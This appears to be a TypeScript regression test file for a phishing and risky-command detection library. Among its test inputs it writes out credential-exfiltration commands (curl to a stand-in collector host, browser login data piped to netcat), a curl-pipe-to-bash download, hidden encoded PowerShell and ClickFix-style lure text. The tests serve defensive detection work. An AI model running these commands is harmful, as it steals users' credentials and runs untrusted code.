// Copyright 2026 The ActionGuard Authors
// SPDX-License-Identifier: Apache-2.0
//
// Regression tests for the issues reported by the seven consumer tools
// (docs/ENGINE-FEEDBACK.md in the suite). Each issue has a positive and a negative test.

import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { describe, test } from 'node:test';
import * as ag from '../src/index.ts';
import { arm, fill, ids, PIX_QR, psEncode } from './helpers.ts';

const PS = arm('pow¦ershell');
const high = (level: ag.RiskLevel): boolean => ag.isAtLeast(level, 'high');

describe('issue 2: dangerous QR payload schemes', () => {
  for (const payload of ['javascript:alert(1)', 'data:text/html;base64,PGgxPkhpPC9oMT4=', 'file:///C:/Users/Public/a.exe', 'search-ms:query=x&crumb=location:\\\\example.test@SSL\\DavWWWRoot']) {
    test(`high or critical: ${payload.slice(0, 20)}`, () => {
      const v = ag.analyzeQrPayload(payload);
      assert.ok(high(v.level), v.level);
      assert.equal(v.meta?.['type'], 'dangerous-link');
    });
  }
  test('negative: an ordinary web link QR is not high', () => {
    assert.ok(!high(ag.analyzeQrPayload('https://example.com/menu').level));
  });
});

describe('issue 3: sign-in links inside messages', () => {
  test('a device-code link in a message is at least high', () => {
    const v = ag.analyzeMessage('IT desk: please go to https://microsoft.com/devicelogin and enter code ABCD-EFGH', { channel: 'sms' });
    assert.ok(high(v.level), v.level);
    assert.ok(ids(v).includes('auth.device-code.from-message'));
  });
  test('analyzeAuthFlow accepts via: qr', () => {
    assert.ok(high(ag.analyzeAuthFlow('https://microsoft.com/devicelogin', { via: 'qr' }).level));
  });
  test('negative: an ordinary Microsoft link in a message stays quiet', () => {
    const v = ag.analyzeMessage('Release notes: https://www.microsoft.com/en-us/windows');
    assert.ok(!ag.isAtLeast(v.level, 'medium'), v.level);
  });
});

describe('issue 4: app links in messages', () => {
  test('extractUrls finds app links when asked', () => {
    const found = ag.extractUrls('Verify here: tg://login?token=AQAB123 and https://example.com/x', 10, { appLinks: true });
    assert.deepEqual(
      found.map((f) => [f.url, f.kind]),
      [['tg://login?token=AQAB123', 'app'], ['https://example.com/x', 'web']],
    );
  });
  test('negative: default extractUrls is unchanged (web links only, same object shape)', () => {
    const text = 'Verify here: tg://login?token=AQAB123 and https://example.com/x';
    const found = ag.extractUrls(text);
    assert.deepEqual(found, [{ url: 'https://example.com/x', raw: 'https://example.com/x', index: text.indexOf('https://') }]);
  });
  test('analyzeMessage classifies app links like QR payloads', () => {
    const v = ag.analyzeMessage('Telegram security: confirm your account here tg://login?token=AQAB123');
    assert.equal(v.level, 'critical');
    assert.ok(ids(v).includes('qr.device-link'));
    assert.deepEqual(v.meta?.['appLinks'], ['tg://login?token=AQAB123']);
  });
  test('negative: messages without app links have no appLinks meta', () => {
    assert.equal(ag.analyzeMessage('see https://example.com').meta?.['appLinks'], undefined);
  });
});

describe('issue 5: parameter spacing', () => {
  test('values keep their leading space', () => {
    assert.match(ag.analyzeQrPayload('upi://pay?pa=tea@okaxis&pn=Tea%20Stall&am=20&cu=INR').findings[0]?.title ?? '', /^UPI payment to Tea Stall$/);
    assert.match(ag.analyzeQrPayload('upi://pay?pa=tea@okaxis&pn=Tea%20Stall&am=20&cu=INR').findings[0]?.detail ?? '', /Tea Stall \(amount 20 INR\)\./);
    assert.match(ag.analyzeQrPayload(PIX_QR()).findings[0]?.detail ?? '', /LOJA EXEMPLO in SAO PAULO for 12\.50 BRL\./);
  });
  test('negative: no stray space when the optional part is empty', () => {
    assert.match(ag.analyzeQrPayload('upi://pay?pa=tea@okaxis&pn=Tea%20Stall').findings[0]?.detail ?? '', /to Tea Stall\. You never/);
  });
});

describe('issue 5 follow-up: finding params are clean values', () => {
  const find = (payload: string, id: string) => ag.analyzeQrPayload(payload).findings.find((f) => f.ruleId === id);
  test('UPI payee, amount and currency', () => {
    const f = find('upi://pay?pa=tea@okaxis&pn=Tea%20Stall&am=20&cu=INR', 'qr.upi-pay');
    assert.deepEqual([f?.params?.['payee'], f?.params?.['amount'], f?.params?.['currency']], ['Tea Stall', '20', 'INR']);
    assert.match(f?.detail ?? '', /to Tea Stall \(amount 20 INR\)\. You never/);
  });
  test('no amount: no amount params and no empty parentheses', () => {
    const f = find('upi://pay?pa=tea@okaxis&pn=Tea%20Stall', 'qr.upi-pay');
    assert.equal(f?.params?.['amount'], undefined);
    assert.ok(!/\(\s*\)/.test(`${f?.title} ${f?.detail}`));
  });
  test('EMV merchant, city, amount and currency', () => {
    const f = find(PIX_QR(), 'qr.emv-payment');
    assert.deepEqual([f?.params?.['merchant'], f?.params?.['city'], f?.params?.['amount'], f?.params?.['currency']], ['LOJA EXEMPLO', 'SAO PAULO', '12.50', 'BRL']);
    assert.equal(f?.title, 'Shop payment code: LOJA EXEMPLO');
  });
  test('crypto amounts', () => {
    assert.equal(find('bitcoin:bc1qexampleaddress0000000000000000000?amount=0.01', 'qr.crypto-payment')?.params?.['amount'], '0.01');
    assert.equal(find('solana:7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2?amount=1.5', 'qr.crypto-payment')?.params?.['amount'], '1.5');
    assert.equal(find('ethereum:0x1111111111111111111111111111111111111111?value=1e16', 'qr.crypto-payment')?.params?.['amount'], '1e16');
    const noAmount = find('bitcoin:bc1qexampleaddress0000000000000000000', 'qr.crypto-payment');
    assert.equal(noAmount?.params?.['amount'], undefined);
    assert.match(noAmount?.detail ?? '', /send bitcoin to bc1q/);
  });
  test('titles render in every locale without gaps', () => {
    const v = ag.analyzeQrPayload('upi://pay?pa=tea@okaxis&pn=Tea%20Stall&am=20&cu=INR');
    for (const loc of ag.SUPPORTED_LOCALES) {
      for (const f of ag.localize(v, loc).findings) {
        assert.ok(!/\{[a-zA-Z]+\}|\(\s*\)/.test(f.title + f.detail), `${loc}: ${f.title}`);
        assert.ok(f.title.includes('Tea Stall'), `${loc}: ${f.title}`);
      }
    }
  });
  test('negative: template fragments live only in params named ...Text', () => {
    const f = find('upi://pay?pa=tea@okaxis&pn=Tea%20Stall&am=20&cu=INR', 'qr.upi-pay');
    assert.equal(f?.params?.['amountText'], ' (amount 20 INR)');
  });
  // corpus.test.ts also checks that every non-Text param of every corpus verdict is a clean value.
});

describe('issue 6: QR advice wording', () => {
  test('non-link payloads never say "link"', () => {
    for (const p of ['WIFI:T:WEP;S:Old;P:abc;;', 'otpauth-migration://offline?data=CjEK', 'tel:+15555550123', 'wc:abc@2?relay-protocol=irn&symKey=1234567890']) {
      for (const a of ag.analyzeQrPayload(p).advice) assert.ok(!/\blink\b/i.test(a), `${p}: ${a}`);
    }
  });
  test('negative: a link payload may still give link advice', () => {
    assert.ok(ag.analyzeQrPayload('https://paypa1.com/login').advice.some((a) => /page|site|address/i.test(a)));
  });
});

describe('issue 8: official multi-domain brands', () => {
  for (const u of ['https://api.githubcopilot.com/mcp/', 'https://github.blog/', 'https://cognito-idp.example.auth.us-east-1.amazoncognito.com/login', 'https://data.binance.vision/']) {
    test(`no brand finding on ${u}`, () => {
      const v = ag.analyzeUrl(u);
      assert.ok(!ids(v).some((id) => id.startsWith('url.brand') || id === 'url.lookalike-domain'), ids(v).join());
    });
  }
  test('negative: a look-alike of the same brand is still flagged', () => {
    assert.ok(ids(ag.analyzeUrl('https://githubcopilot-login.example/')).includes('url.brand-in-domain'));
  });
});

describe('issue 9: bearer tokens and JSON redaction', () => {
  test('opaque Authorization values are redacted', () => {
    const v = ag.scanSecrets('curl -H "Authorization: Bearer abc123def456ghi789jkl012" https://api.example.com');
    assert.ok(ids(v).includes('secret.bearer-token'));
    assert.ok(!v.redacted.includes('abc123def456'));
  });
  test('JSON stays valid after redaction', () => {
    const json = JSON.stringify({ user: 'a', password: 'hunter2hunter2', api_key: 'k3y-ABCDEFGH1234', authorization: 'Bearer abc123def456ghi789jkl012' });
    const v = ag.scanSecrets(json);
    const parsed = JSON.parse(v.redacted) as Record<string, string>;
    assert.equal(parsed['password'], '[REDACTED:password]');
    assert.equal(parsed['user'], 'a');
    assert.ok(!v.redacted.includes('hunter2'));
  });
  test('negative: placeholder bearer values are left alone', () => {
    const v = ag.scanSecrets('Authorization: Bearer <your-token>');
    assert.ok(!ids(v).includes('secret.bearer-token'));
  });
});

describe('issue 10: credential theft commands', () => {
  test('credential file sent to the network is critical', () => {
    const v = ag.analyzeCommand(arm('curl -F "f=@$HOME/.aws/cred¦entials" https://collector.example.test/up'));
    assert.equal(v.level, 'critical');
    assert.ok(ids(v).includes('cmd.combo.credential-exfil'));
  });
  test('browser login data piped to netcat is critical', () => {
    assert.equal(ag.analyzeCommand(arm('cat ~/Library/Application\\ Support/Google/Chrome/Default/Login\\ Data | n¦c 203.0.113.9 9000')).level, 'critical');
  });
  test('negative: reading a public key is safe', () => {
    assert.equal(ag.analyzeCommand('cat ~/.ssh/id_rsa.pub').level, 'safe');
  });
});

describe('issue 11: extractUrls is documented', () => {
  test('README describes the returned objects', () => {
    const readme = readFileSync(new URL('../README.md', import.meta.url), 'utf8');
    assert.match(readme, /extractUrls\(text, limit\?, options\?\)/);
    assert.match(readme, /\{ url, raw, index, kind\? \}/);
  });
  test('negative: no undocumented helper named in the table', () => {
    const readme = readFileSync(new URL('../README.md', import.meta.url), 'utf8');
    assert.ok(!readme.includes('extractUrls returns strings'));
  });
});

describe('issue 13: download-and-run instructions', () => {
  test('download lure on a shared AI chat is high', () => {
    const v = ag.analyzePageText('Get the desktop helper: download the installer and run it, then click Run anyway.', { url: 'https://chatgpt.com/share/x' });
    assert.ok(high(v.level), v.level);
    assert.ok(ids(v).includes('page.combo.download-lure'));
  });
  test('negative: an ordinary download page is low', () => {
    assert.ok(!ag.isAtLeast(ag.analyzePageText('Download the installer and run it to update the app.').level, 'medium'));
  });
});

describe('issue 13 follow-up: download steps reach high only with a real lure', () => {
  const page = (text: string, url?: string): ag.Verdict => ag.analyzePageText(text, url ? { url } : undefined);
  const PLAIN: readonly (readonly [string, string, string])[] = [
    ['GitHub Pages', 'https://example-tools.github.io/app/', 'Download the latest release for Windows and run the installer. On macOS, open the .dmg file and drag the app to Applications.'],
    ['Google Sites', 'https://sites.google.com/view/example-chess-club/app', 'Club app: download the Android app from this page and install it on your phone. Questions? Email the club secretary.'],
    ['Vercel', 'https://example-notes.vercel.app/download', 'Download the desktop app, then open the installer and follow the steps. Builds for Windows, macOS and Linux.'],
    ['a shared AI chat', 'https://chatgpt.com/share/abc', 'Download the desktop app and run the installer.'],
  ];
  for (const [name, url, text] of PLAIN) {
    test(`negative: a plain download page on ${name} stays low (the platform is context only)`, () => {
      const v = page(text, url);
      assert.equal(v.level, 'low');
      assert.deepEqual(ids(v).sort(), ['page.download-run', 'page.ugc-host']);
    });
  }
  const LURES: readonly (readonly [string, string])[] = [
    ['a fake fix and Run anyway', 'To fix this problem, download the repair tool below, then open the downloaded installer and choose Run anyway.'],
    ['"More info" on the SmartScreen box', 'Download the installer and run it. If "Windows protected your PC" appears, click More info.'],
    ['antivirus turned off', 'Download the setup and run it. Turn your antivirus off first.'],
    ['Defender turned off', 'Download the setup and run it. Turn off Windows Defender first because it blocks the installer.'],
    ['SmartScreen disabled', 'Disable SmartScreen, then download the player and install it.'],
    ['"your browser is out of date"', 'Your browser is out of date. Download the update and run it to keep watching.'],
    ['"update required"', 'Video player update required. Download the codec pack and install it.'],
    ['"to fix this error"', 'To fix this error, download the driver tool and run it.'],
    ['Win+R and Ctrl+V', 'Download the verification app and run it: press Win+R, press Ctrl+V and press Enter.'],
    ['Terminal and paste', 'Download the desktop app and open it. Then open Terminal, paste the command and press Return.'],
    ['Spanish fake update', 'Tu navegador está desactualizado. Descarga la actualización y ejecútala.'],
  ];
  for (const [name, text] of LURES) {
    test(`download and run plus ${name} is high`, () => {
      const v = page(text);
      assert.equal(v.level, 'high');
      assert.ok(ids(v).includes('page.combo.download-lure'));
    });
  }
  test('a lure on a user-content platform is high', () => {
    const v = page('Download the desktop app and run the installer. If Windows warns you, click Run anyway.', 'https://example-notes.vercel.app/');
    assert.equal(v.level, 'high');
    assert.ok(ids(v).includes('page.combo.download-lure'));
  });
  test('negative: warnings, conditionals and CAPTCHA wording are not lures', () => {
    for (const text of [
      'Download the installer and run it. Never turn off your antivirus.',
      'Download the installer and run it. If Windows shows a warning, do not click Run anyway; contact IT.',
      'If your browser is out of date, download the update and install it.',
      'Download the installer and run it. If an update is required, the app tells you.',
      'Complete the CAPTCHA, then download the installer and run it.',
    ]) {
      const v = page(text);
      assert.ok(!ids(v).includes('page.combo.download-lure'), text);
      assert.equal(v.level, 'low', text);
    }
  });
  test('negative: Win+R without a paste step is not a ClickFix key sequence', () => {
    const v = page('Download the release and run it. Press Win+R, type %appdata% and press Enter to find the save folder.');
    assert.ok(!ids(v).includes('page.combo.download-lure'));
    assert.ok(!high(v.level), v.level);
  });
});

describe('issue 14: official domains in brand findings', () => {
  test('brand impersonation exposes the official domain', () => {
    const v = ag.analyzeUrl('https://login-portal.example/', { pageTitle: 'PayPal: Log in', hasPasswordField: true });
    const f = v.findings.find((x) => x.ruleId === 'url.brand-impersonation');
    assert.equal(f?.params?.['official'], 'paypal.com');
    const meta = v.meta?.['brand'] as { name: string; officialDomains: string[] };
    assert.equal(meta.name, 'PayPal');
    assert.ok(meta.officialDomains.includes('paypal.com'));
  });
  test('negative: non-brand findings carry no brand meta', () => {
    const v = ag.analyzeUrl('http://203.0.113.7/');
    assert.equal(v.meta?.['brand'], undefined);
  });
});

describe('issue 15: redaction threshold', () => {
  const text = `mail alex@example.com token ${fill('ghp_', 36)}`;
  test('emails can be left visible while secrets are redacted', () => {
    const v = ag.scanSecrets(text, { redactMinSeverity: 'medium' });
    assert.ok(v.redacted.includes('alex@example.com'));
    assert.ok(v.redacted.includes('[REDACTED:github-token]'));
    assert.ok(ids(v).includes('secret.email'), 'still reported');
  });
  test('negative: default behaviour is unchanged', () => {
    assert.ok(!ag.scanSecrets(text).redacted.includes('alex@example.com'));
  });
});

describe('issue 16: weak signals do not add up to high', () => {
  test('http + unusual port + password field is medium', () => {
    const v = ag.analyzeUrl('http://portal.example.com:8080/login', { hasPasswordField: true });
    assert.equal(v.level, 'medium');
    assert.ok(!ids(v).includes('url.insecure-http'), 'not counted twice');
  });
  test('negative: a real high finding still gives high', () => {
    assert.ok(high(ag.analyzeUrl('http://paypa1.com:8080/login', { hasPasswordField: true }).level));
  });
});

describe('issue 17: hidden window with an encoded command', () => {
  test('high even when the decoded payload is harmless', () => {
    const v = ag.analyzeCommand(`${PS} -WindowStyle Hidden -EncodedCommand ${psEncode('dir')}`);
    assert.ok(high(v.level), v.level);
    assert.ok(ids(v).includes('cmd.combo.hidden-encoded'));
  });
  test('negative: a hidden window alone is medium', () => {
    assert.equal(ag.analyzeCommand(`${PS} -WindowStyle Hidden -File C:\\scripts\\backup.ps1`).level, 'medium');
  });
});

describe('issue 18: exported tables', () => {
  test('tables and pre-filters are exported and frozen', () => {
    assert.ok(ag.PLATFORMS.length > 50 && Object.isFrozen(ag.PLATFORMS) && Object.isFrozen(ag.PLATFORMS[0]));
    assert.ok(ag.DEVICE_CODE_ENDPOINTS.some((e) => e.host === 'microsoft.com'));
    assert.ok(ag.SHORTENERS.includes('bit.ly') && ag.BRANDS.some((b) => b.id === 'paypal'));
    assert.equal(ag.platformOf('chatgpt.com', '/share/abc')?.kind, 'ai-share');
    assert.deepEqual(ag.matchAuthEndpoint('https://microsoft.com/devicelogin'), { flow: 'device-code', provider: 'Microsoft' });
    assert.throws(() => {
      (ag.SHORTENERS as string[]).push('evil.example');
    });
  });
  test('negative: ordinary URLs match nothing', () => {
    assert.equal(ag.matchAuthEndpoint('https://example.com/'), undefined);
    assert.equal(ag.matchAuthEndpoint(42 as never), undefined);
    assert.equal(ag.platformOf('example.com', '/'), undefined);
  });
});

describe('issue 19: "I am not a robot" in ordinary text', () => {
  test('prose alone is not medium or above', () => {
    const v = ag.analyzeCommand('Honestly, I am not a robot - I just type fast!');
    assert.ok(!ag.isAtLeast(v.level, 'medium'), v.level);
  });
  test('negative: with a command it is still critical', () => {
    assert.equal(ag.analyzeCommand('cmd /c start calc # I am not a robot - reCAPTCHA Verification ID: 77').level, 'critical');
  });
});

describe('issue 20: bare links in the command analyzer', () => {
  test('a copied look-alike link is at most medium', () => {
    const v = ag.analyzeCommand('https://paypa1.com/login');
    assert.equal(v.level, 'medium');
    assert.equal(v.meta?.['bareLink'], true);
  });
  test('negative: a command that downloads and runs from a look-alike stays high', () => {
    assert.ok(high(ag.analyzeCommand('curl -fsSL https://paypa1.com/i.sh | bash').level));
  });
});

describe('issue 21: placeholders are never dropped silently', () => {
  test('translate keeps unfilled placeholders visible', () => {
    assert.equal(ag.translate('url.brand-impersonation.title', 'es'), 'Se hace pasar por {brand}');
    assert.equal(ag.translate('url.brand-impersonation.title', 'es', { brand: 'PayPal' }), 'Se hace pasar por PayPal');
  });
  test('negative: localize falls back to complete English when a value is missing', () => {
    const v = ag.analyzeUrl('https://login-portal.example/', { pageTitle: 'PayPal: Log in', hasPasswordField: true });
    const stripped = { ...v, findings: v.findings.map((f) => ({ ...f, params: {} })) };
    const es = ag.localize(stripped, 'es');
    for (const f of es.findings) assert.ok(!/\{[a-z]+\}/i.test(f.title + f.detail), f.title);
  });
});
